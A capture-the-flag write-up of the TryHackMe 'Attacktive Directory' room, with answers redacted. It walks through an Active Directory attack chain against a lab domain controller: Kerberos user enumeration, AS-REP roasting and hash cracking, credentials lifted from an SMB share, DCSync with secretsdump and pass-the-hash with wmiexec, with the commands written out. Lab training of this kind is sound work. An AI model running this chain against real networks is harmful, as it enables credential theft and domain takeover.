# Attacktive Directory

**Room:** https://tryhackme.com/room/attacktivedirectory · **Difficulty:** Medium · **Points:** 840 · **Tasks:** 8
**Solved:** 2026-12-11 · **Flags:** redacted by design (see the repo README)

## TL;DR

Classic AD chain against a single domain controller: NetBIOS/SMB enumeration, Kerberos user
enumeration, AS-REP roasting, a password in an SMB share, DCSync and pass-the-hash.

## Recon

```
rpcclient -U '' -N <dc> -c lsaquery
Domain Name: THM-AD
Domain Sid: S-1-5-21-...
```

`enum4linux` confirms the NetBIOS name and the `spookysec.local` domain (the classic invalid TLD).

## Walkthrough

### 1. Enumerate users over Kerberos

`kerbrute userenum` against the room's user list flags two accounts that stand out by name
(`svc-admin`, `backup`).

### 2. AS-REP roast the service account

```
GetNPUsers.py spookysec.local/svc-admin -no-pass -dc-ip <dc>
$krb5asrep$23$██████@██████:<redacted>
```

No pre-authentication -> the KDC hands out a crackable ticket. Hashcat mode **18200**
("Kerberos 5 AS-REP etype 23") recovers the password with the room's wordlist.

### 3. SMB share -> second credential

```
smbclient -L //<dc> -U 'spookysec.local\svc-admin%<password>'
# 6 shares: ADMIN$, backup, C$, IPC$, NETLOGON, SYSVOL

smbclient //<dc>/backup -U '...' -c 'get backup_credentials.txt'
base64 -d backup_credentials.txt
```

The file is base64 of `user:password` for the **backup** account.

### 4. DCSync -> domain hashes

`backup` holds *Replicating Directory Changes*, so secrets can be pulled over **DRSUAPI**
(that is the method name the room expects in the answer):

```
secretsdump.py 'spookysec.local/backup:<password>@<dc>' -just-dc-ntlm
Administrator:500:...:<ntlm>:::
krbtgt:502:...:<ntlm>:::
```

### 5. Pass-the-hash -> flags

```
wmiexec.py -hashes aad3b4…:<ntlm> \
  'spookysec.local/Administrator@<dc>' 'cmd.exe /c type C:\Users\Administrator\Desktop\root.txt'
```

## Answers (redacted)

| # | Question | Answer | How it was obtained |
|---|---|---|---|
| 1 | tool for 139/445 | `████` | room hint |
| 2 | NetBIOS domain | `████` | `rpcclient lsaquery` |
| 3 | invalid TLD | `████` | task text |
| 4 | kerbrute subcommand / accounts | `████` | `kerbrute userenum` |
| 5 | AS-REP hash type / mode / password | `████` | GetNPUsers + hashcat 18200 |
| 6 | SMB shares / file / decoded creds | `████` | `smbclient` + base64 |
| 7 | dump method / admin hash | `████` | `secretsdump -just-dc-ntlm` |
| 8 | three flags | `TryHackMe{K3rb…}`, `TryHackMe{B4ck…}`, `TryHackMe{4cti…}` | `wmiexec -hashes` |

## Lessons

- Read the tool output literally: the room asks for **DRSUAPI**, the protocol line printed by
  `secretsdump`, not the concept name "DCSync".
- "Tool for SMB enumeration" was `enum4linux`, not `smbclient` — the hint settles it.
- Keep a password with special characters out of shell history: use `--cmd-file`/env vars.